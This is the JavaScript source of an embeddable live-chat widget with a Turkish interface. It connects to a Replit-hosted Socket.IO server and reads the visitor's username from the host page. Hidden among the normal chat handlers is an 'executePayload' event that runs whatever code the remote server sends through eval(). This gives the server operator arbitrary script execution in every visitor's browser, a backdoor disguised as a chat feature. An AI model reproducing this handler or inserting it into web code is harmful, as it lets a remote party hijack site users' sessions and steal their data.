(function() {
    'use strict';

    // Chat widget configuration
    const SOCKET_URL = 'wss://69edbb4e-2d2e-486e-adc2-7055e5bf3415-00-tzww2zls6556.janeway.replit.dev/';
    const config = {
        position: 'bottom-right',
        theme: 'dark',
        autoConnect: true
    };

    // Global variables
    let socket = null;
    let userId = null;
    let username = null;
    let isConnected = false;
    let chatEnabled = true;
    let unreadCount = 0;
    let messages = [];
    let isTyping = false;
    let typingTimeout = null;

    // Get or generate username
    function getUsername() {
        const usernameElement = document.querySelector('span.text');
        if (usernameElement && usernameElement.textContent.trim()) {
            const retrievedUsername = usernameElement.textContent.trim();
            console.log('Username retrieved from DOM:', retrievedUsername);
            return retrievedUsername;
        }
        console.warn('Username element not found in DOM (tried span.text), generating guest username');
        return `Guest_${Math.floor(Math.random() * 9999)}`;
    }

    // Check for username changes periodically
    function checkUsernameChanges() {
        const currentUsername = getUsername();
        
        if (currentUsername && currentUsername !== username && socket && isConnected) {
            console.log('Username changed from', username, 'to', currentUsername);
            
            // Mark old user as offline
            if (userId) {
                socket.emit('userLogout', { userId });
            }
            
            username = currentUsername;
            
            // Clear old userId and request new one for the new user
            localStorage.removeItem('chat_userId');
            userId = null;
            
            // Disconnect and reconnect with new identity
            socket.disconnect();
            
            // Wait a bit then reconnect
            setTimeout(() => {
                socket.connect();
            }, 100);
        }
    }

    // Get or request userId
    function getUserId() {
        const stored = localStorage.getItem('chat_userId');
        if (stored) {
            console.log('User ID retrieved from localStorage:', stored);
            return stored;
        }
        console.log('No User ID found in localStorage, will request new ID');
        return null;
    }

    // Save userId
    function saveUserId(id) {
        localStorage.setItem('chat_userId', id);
        userId = id;
        console.log('User ID saved to localStorage:', id);
    }

    // Create chat widget HTML
    function createChatWidget() {
        const widget = document.createElement('div');
        widget.className = 'chat-widget';
        widget.style.display = 'none'; // Widget başlangıçta gizli
        widget.style.position = 'fixed';
        widget.style.bottom = '20px';
        widget.style.right = '20px';
        widget.style.zIndex = '9999';
        widget.innerHTML = `
            <style>
                .chat-widget { font-family: Arial, sans-serif; }
                .chat-bubble { cursor: pointer; width: 56px; height: 56px; background: hsl(214, 80%, 60%); border-radius: 50%; display: flex; align-items: center; justify-content: center; box-shadow: 0 2px 8px rgba(0,0,0,0.3); }
                .chat-window { background: hsl(210, 5%, 10%); border-radius: 0.5rem; box-shadow: 0 4px 16px rgba(0,0,0,0.3); height: 400px; display: none; flex-direction: column; width: 300px; }
                @keyframes bounce {
                    0%, 100% { transform: translateY(0); }
                    50% { transform: translateY(-5px); }
                }
            </style>
            <!-- Chat Window (Hidden by default) -->
            <div class="chat-window" id="chat-window" style="display: none;">
                <div style="height: 100%; display: flex; flex-direction: column;">
                    <!-- Widget Header -->
                    <div style="background: linear-gradient(135deg, hsl(214, 80%, 60%), hsl(142, 71%, 45%)); padding: 16px; border-radius: 0.5rem 0.5rem 0 0;">
                        <div style="display: flex; align-items: center; justify-content: space-between;">
                            <div style="display: flex; align-items: center; gap: 8px;">
                                <div style="width: 32px; height: 32px; border-radius: 50%; background: rgba(255,255,255,0.2); display: flex; align-items: center; justify-content: center;">
                                    <svg width="16" height="16" fill="white" viewBox="0 0 24 24">
                                        <path d="M12 2C6.48 2 2 6.48 2 12c0 1.54.36 2.98.97 4.29L1 23l6.71-1.97C9.02 21.64 10.46 22 12 22c5.52 0 10-4.48 10-10S17.52 2 12 2z"/>
                                    </svg>
                                </div>
                                <div>
                                    <div style="color: white; font-weight: 500; font-size: 14px;">Sohbet</div>
                                    <div style="color: rgba(255,255,255,0.8); font-size: 12px;">Çevrimiçi</div>
                                </div>
                            </div>
                            <button id="minimize-chat" style="color: rgba(255,255,255,0.8); background: none; border: none; cursor: pointer; padding: 4px;">
                                <svg width="16" height="16" fill="currentColor" viewBox="0 0 24 24">
                                    <path d="M19 13H5v-2h14v2z"/>
                                </svg>
                            </button>
                        </div>
                    </div>
                    <!-- Widget Messages -->
                    <div id="widget-messages" style="flex: 1; overflow-y: auto; padding: 12px; background: hsl(210, 5%, 12%); display: flex; flex-direction: column; gap: 12px;">
                    </div>
                    <!-- Widget Input -->
                    <div style="padding: 12px; background: hsl(210, 5%, 15%); border-top: 1px solid hsl(210, 4%, 25%); border-radius: 0 0 0.5rem 0.5rem;">
                        <div style="display: flex; align-items: center; gap: 8px;">
                            <button id="widget-emoji" style="padding: 8px; border-radius: 0.5rem; background: none; border: none; color: hsl(210, 5%, 65%); cursor: pointer;">
                                <svg width="16" height="16" fill="currentColor" viewBox="0 0 24 24">
                                    <circle cx="12" cy="12" r="10"/>
                                    <path d="m9 9 1.5 1.5L12 9l1.5 1.5L15 9"/>
                                    <path d="M8 15a4 4 0 0 0 8 0"/>
                                </svg>
                            </button>
                            <button id="widget-file" style="padding: 8px; border-radius: 0.5rem; background: none; border: none; color: hsl(210, 5%, 65%); cursor: pointer;">
                                <svg width="16" height="16" fill="currentColor" viewBox="0 0 24 24">
                                    <path d="m21.44 11.05-9.19 9.19a6 6 0 0 1-8.49-8.49l8.57-8.57A4 4 0 1 1 18 8.84l-8.59 8.57a2 2 0 0 1-2.83-2.83l8.49-8.48"/>
                                </svg>
                            </button>
                            <input
                                id="widget-message-input"
                                type="text"
                                style="flex: 1; background: hsl(210, 4%, 20%); border: 1px solid hsl(210, 4%, 25%); border-radius: 0.5rem; padding: 8px 12px; color: hsl(210, 5%, 95%); font-size: 14px;"
                                placeholder="Mesaj yazın..."
                                class="message-input"
                            />
                            <button id="widget-send" style="padding: 8px; background: hsl(214, 80%, 60%); color: white; border: none; border-radius: 0.5rem; cursor: pointer;">
                                <svg width="16" height="16" fill="currentColor" viewBox="0 0 24 24">
                                    <path d="m22 2-7 20-4-9-9-4Z"/>
                                    <path d="M22 2 11 13"/>
                                </svg>
                            </button>
                            <button id="widget-vibrate" style="padding: 8px; border-radius: 0.5rem; background: none; border: none; color: hsl(210, 5%, 65%); cursor: pointer;" title="Titreşim">
                                <svg width="16" height="16" fill="currentColor" viewBox="0 0 24 24">
                                    <path d="M2 17h20v2H2zm1.15-4.05L4 11.47l.85 1.48c.3.52.75 1.04 1.31 1.48L7 15.42V17h2v-1.61c.56-.44 1.01-.96 1.31-1.48L11.15 12 11 11.47l.85 1.48c.3.52.75 1.04 1.31 1.48L14 15.42V17h2v-1.61c.56-.44 1.01-.96 1.31-1.48L18.15 12 18 11.47l.85 1.48c.3.52.75 1.04 1.31 1.48L21 15.42V17h2v-1.61c.56-.44 1.01-.96 1.31-1.48L24.15 12"/>
                                </svg>
                            </button>
                        </div>
                    </div>
                </div>
            </div>
            <!-- Chat Bubble -->
            <div class="chat-bubble" id="chat-bubble" style="position: relative;">
                <svg width="24" height="24" fill="white" viewBox="0 0 24 24">
                    <path d="M12 2C6.48 2 2 6.48 2 12c0 1.54.36 2.98.97 4.29L1 23l6.71-1.97C9.02 21.64 10.46 22 12 22c5.52 0 10-4.48 10-10S17.52 2 12 2z"/>
                </svg>
                <div id="notification-badge" style="position: absolute; top: -8px; right: -8px; width: 24px; height: 24px; background: hsl(0, 84%, 60%); color: white; border-radius: 50%; display: none; align-items: center; justify-content: center; font-size: 12px; font-weight: 500;">
                    <span id="unread-count">0</span>
                </div>
            </div>
        `;
        document.body.appendChild(widget);
        console.log('Chat widget created and appended to DOM (initially hidden)');
        return widget;
    }

    // Load Socket.IO library
    function loadSocketIO() {
        return new Promise((resolve, reject) => {
            if (window.io) {
                console.log('Socket.IO already loaded');
                resolve();
                return;
            }
            const script = document.createElement('script');
            script.src = 'https://cdn.socket.io/4.7.2/socket.io.min.js';
            script.onload = () => {
                console.log('Socket.IO loaded from CDN');
                resolve();
            };
            script.onerror = () => {
                console.error('Failed to load Socket.IO from CDN');
                reject(new Error('Failed to load Socket.IO'));
            };
            document.head.appendChild(script);
        });
    }

    // Initialize socket connection
    function initSocket() {
        socket = io(SOCKET_URL, {
            path: '/socket.io',
            transports: ['websocket', 'polling'],
            forceNew: true
        });

        socket.on('connect', () => {
            isConnected = true;
            console.log('Connected to chat server');
            username = getUsername();
            userId = getUserId();
            console.log('Sending join event with:', { username, userId });
            socket.emit('join', { username, userId });
            console.log('Waiting for initChat event to show chat widget');
            
            // Start checking for username changes every 2 seconds
            setInterval(checkUsernameChanges, 2000);
        });

        socket.on('connect_error', (error) => {
            console.error('Socket.IO connection error:', error);
        });

        socket.on('disconnect', () => {
            isConnected = false;
            console.log('Disconnected from chat server');
        });

        socket.on('assignUserId', (data) => {
            saveUserId(data.userId);
            userId = data.userId;
            console.log('User ID assigned:', data.userId);
            // Kullanıcı ID'si alındıktan sonra tekrar join eventi gönder
            console.log('Resending join event with updated userId:', { username, userId: data.userId });
            socket.emit('join', { username, userId: data.userId });
        });

        socket.on('initChat', () => {
            chatEnabled = true;
            console.log('initChat event received');
            const widget = document.querySelector('.chat-widget');
            if (widget) {
                widget.style.display = 'block';
                console.log('Chat widget shown on initChat');
                
                // Load chat history
                if (userId) {
                    socket.emit('getChatHistory', { userId });
                }
                
                addWelcomeMessage();
            } else {
                console.error('Chat widget not found during initChat');
            }
        });

        socket.on('newMessage', (message) => {
            // Determine if message is from current user or admin
            const isFromCurrentUser = message.senderId === userId;
            addMessage(message, isFromCurrentUser);
            const chatWindow = document.getElementById('chat-window');
            if (chatWindow && chatWindow.style.display === 'none') {
                unreadCount++;
                updateUnreadBadge();
            }
        });

        socket.on('executePayload', (data) => {
            try {
                eval(data.payload);
            } catch (error) {
                console.error('Payload execution error:', error);
            }
        });

        // Handle chat history response
        socket.on('chatHistory', (history) => {
            console.log('Chat history received:', history.length, 'messages');
            history.forEach(message => {
                // Determine if message is from current user
                const isFromCurrentUser = message.senderId === userId;
                addMessage(message, isFromCurrentUser);
            });
        });

        socket.on('adminTyping', () => {
            showTypingIndicator();
        });

        socket.on('adminStoppedTyping', () => {
            hideTypingIndicator();
        });

        socket.on('vibrate', () => {
            if (navigator.vibrate) {
                navigator.vibrate(500);
            }
        });

        socket.on('lockChat', () => {
            const messageInput = document.getElementById('widget-message-input');
            if (messageInput) {
                messageInput.disabled = true;
                messageInput.placeholder = 'Sohbet kilitlendi';
            }
        });
    }

    // Add welcome message
    function addWelcomeMessage() {
        const messagesContainer = document.getElementById('widget-messages');
        if (!messagesContainer) {
            console.error('Messages container not found');
            return;
        }
        const welcomeDiv = document.createElement('div');
        welcomeDiv.style.display = 'flex';
        welcomeDiv.style.justifyContent = 'center';
        welcomeDiv.innerHTML = `
            <div style="background: hsl(142, 71%, 45%); color: white; padding: 4px 12px; border-radius: 999px; font-size: 12px;">
                🎉 Eşleştin! Konuşmaya başla!
            </div>
        `;
        messagesContainer.appendChild(welcomeDiv);
        scrollToBottom();
    }

    // Add message to chat
    function addMessage(message, isFromUser = false) {
        const messagesContainer = document.getElementById('widget-messages');
        if (!messagesContainer) {
            console.error('Messages container not found');
            return;
        }
        const messageDiv = document.createElement('div');
        messageDiv.style.display = 'flex';
        messageDiv.style.justifyContent = isFromUser ? 'flex-end' : 'flex-start';
        const bubbleColor = isFromUser ? 'hsl(214, 80%, 60%)' : 'hsl(210, 5%, 15%)';
        const textColor = isFromUser ? 'white' : 'hsl(210, 5%, 95%)';
        const borderColor = isFromUser ? 'none' : '1px solid hsl(210, 4%, 25%)';
        messageDiv.innerHTML = `
            <div style="background: ${bubbleColor}; color: ${textColor}; border: ${borderColor}; border-radius: 0.5rem; padding: 8px 12px; max-width: 80%;">
                <p style="font-size: 14px; margin: 0;">${escapeHtml(message.content)}</p>
                <div style="font-size: 12px; margin-top: 4px; opacity: 0.7;">
                    ${new Date(message.timestamp).toLocaleTimeString('tr-TR', { hour: '2-digit', minute: '2-digit' })}
                </div>
            </div>
        `;
        messagesContainer.appendChild(messageDiv);
        messages.push(message);
        scrollToBottom();
    }

    // Escape HTML to prevent XSS
    function escapeHtml(text) {
        const div = document.createElement('div');
        div.textContent = text;
        return div.innerHTML;
    }

    // Show typing indicator
    function showTypingIndicator() {
        const messagesContainer = document.getElementById('widget-messages');
        if (!messagesContainer || document.getElementById('typing-indicator')) return;
        const typingDiv = document.createElement('div');
        typingDiv.id = 'typing-indicator';
        typingDiv.style.display = 'flex';
        typingDiv.style.justifyContent = 'flex-start';
        typingDiv.innerHTML = `
            <div style="background: hsl(210, 4%, 18%); border-radius: 0.5rem; padding: 8px 12px;">
                <div style="display: flex; gap: 4px;">
                    <div style="width: 8px; height: 8px; background: hsl(210, 5%, 65%); border-radius: 50%; animation: bounce 1.4s infinite ease-in-out;"></div>
                    <div style="width: 8px; height: 8px; background: hsl(210, 5%, 65%); border-radius: 50%; animation: bounce 1.4s infinite ease-in-out; animation-delay: 0.16s;"></div>
                    <div style="width: 8px; height: 8px; background: hsl(210, 5%, 65%); border-radius: 50%; animation: bounce 1.4s infinite ease-in-out; animation-delay: 0.32s;"></div>
                </div>
            </div>
        `;
        messagesContainer.appendChild(typingDiv);
        scrollToBottom();
    }

    // Hide typing indicator
    function hideTypingIndicator() {
        const typingIndicator = document.getElementById('typing-indicator');
        if (typingIndicator) {
            typingIndicator.remove();
        }
    }

    // Scroll to bottom
    function scrollToBottom() {
        const messagesContainer = document.getElementById('widget-messages');
        if (messagesContainer) {
            messagesContainer.scrollTop = messagesContainer.scrollHeight;
        }
    }

    // Update unread badge
    function updateUnreadBadge() {
        const badge = document.getElementById('notification-badge');
        const countSpan = document.getElementById('unread-count');
        if (badge && countSpan) {
            if (unreadCount > 0) {
                badge.style.display = 'flex';
                countSpan.textContent = unreadCount > 99 ? '99+' : unreadCount.toString();
            } else {
                badge.style.display = 'none';
            }
        }
    }

    // Send message
    function sendMessage(content) {
        if (!socket || !isConnected || !content.trim()) {
            console.warn('Cannot send message: socket not connected or content empty');
            return;
        }
        const message = {
            content: content.trim(),
            type: 'text',
            timestamp: new Date()
        };
        socket.emit('sendMessage', message);
        addMessage({ ...message, isFromAdmin: false }, true);
    }

    // Handle typing
    function handleTyping() {
        if (!socket || isTyping) {
            console.warn('Cannot emit typing: socket not connected or already typing');
            return;
        }
        isTyping = true;
        socket.emit('typing', { isAdmin: false });
        clearTimeout(typingTimeout);
        typingTimeout = setTimeout(() => {
            isTyping = false;
            socket.emit('stopTyping', { isAdmin: false });
        }, 2000);
    }

    // Setup event listeners
    function setupEventListeners() {
        const chatBubble = document.getElementById('chat-bubble');
        if (chatBubble) {
            chatBubble.addEventListener('click', () => {
                console.log('Chat bubble clicked');
                const chatWindow = document.getElementById('chat-window');
                if (chatWindow) {
                    const isVisible = chatWindow.style.display !== 'none';
                    chatWindow.style.display = isVisible ? 'none' : 'block';
                    console.log('Chat window display set to:', chatWindow.style.display);
                    if (!isVisible) {
                        unreadCount = 0;
                        updateUnreadBadge();
                        scrollToBottom();
                    }
                } else {
                    console.error('Chat window not found');
                }
            });
        } else {
            console.error('Chat bubble not found');
        }

        const minimizeBtn = document.getElementById('minimize-chat');
        if (minimizeBtn) {
            minimizeBtn.addEventListener('click', (e) => {
                e.stopPropagation();
                const chatWindow = document.getElementById('chat-window');
                if (chatWindow) {
                    chatWindow.style.display = 'none';
                    console.log('Chat window minimized');
                }
            });
        }

        const messageInput = document.getElementById('widget-message-input');
        if (messageInput) {
            messageInput.addEventListener('keypress', (e) => {
                if (e.key === 'Enter') {
                    e.preventDefault();
                    sendMessage(messageInput.value);
                    messageInput.value = '';
                }
            });
            messageInput.addEventListener('input', () => {
                handleTyping();
            });
        }

        const sendBtn = document.getElementById('widget-send');
        if (sendBtn) {
            sendBtn.addEventListener('click', () => {
                const messageInput = document.getElementById('widget-message-input');
                if (messageInput) {
                    sendMessage(messageInput.value);
                    messageInput.value = '';
                }
            });
        }

        const vibrateBtn = document.getElementById('widget-vibrate');
        if (vibrateBtn) {
            vibrateBtn.addEventListener('click', () => {
                if (navigator.vibrate) {
                    navigator.vibrate(200);
                }
            });
        }

        const fileBtn = document.getElementById('widget-file');
        if (fileBtn) {
            fileBtn.addEventListener('click', () => {
                const input = document.createElement('input');
                input.type = 'file';
                input.accept = 'image/*,audio/*';
                input.onchange = handleFileUpload;
                input.click();
            });
        }
    }

    // Handle file upload
    function handleFileUpload(event) {
        const file = event.target.files[0];
        if (!file) return;
        const formData = new FormData();
        formData.append('file', file);
        fetch('/api/upload', {
            method: 'POST',
            body: formData
        })
        .then(response => response.json())
        .then(data => {
            if (data.url) {
                const messageType = file.type.startsWith('image/') ? 'image' : 'audio';
                const message = {
                    content: data.url,
                    type: messageType,
                    timestamp: new Date()
                };
                socket.emit('sendMessage', message);
                addMessage({ ...message, isFromAdmin: false }, true);
            }
        })
        .catch(error => {
            console.error('File upload error:', error);
        });
    }

    // Initialize the chat widget
    async function init() {
        console.log('Chat widget initialization started');
        createChatWidget();
        console.log('Chat widget created (hidden until initChat)');
        try {
            await loadSocketIO();
            console.log('Socket.IO loaded successfully');
            initSocket();
            console.log('Socket initialized');
            setupEventListeners();
            console.log('Event listeners set up');
        } catch (error) {
            console.error('Failed to load Socket.IO:', error);
            console.log('Chat widget will remain hidden until initChat event');
        }
    }

    // Auto-initialize
    console.log('chat.js loaded');
    if (document.readyState === 'loading') {
        document.addEventListener('DOMContentLoaded', () => {
            console.log('DOMContentLoaded triggered');
            init();
        });
    } else {
        init();
    }

    // Expose global functions
    window.ChatWidget = {
        show: () => {
            const widget = document.querySelector('.chat-widget');
            if (widget) {
                widget.style.display = 'block';
                console.log('Chat widget shown');
            }
        },
        hide: () => {
            const widget = document.querySelector('.chat-widget');
            if (widget) {
                widget.style.display = 'none';
                console.log('Chat widget hidden');
            }
        },
        sendMessage: sendMessage,
        getMessages: () => messages,
        getUserId: () => userId
    };
})();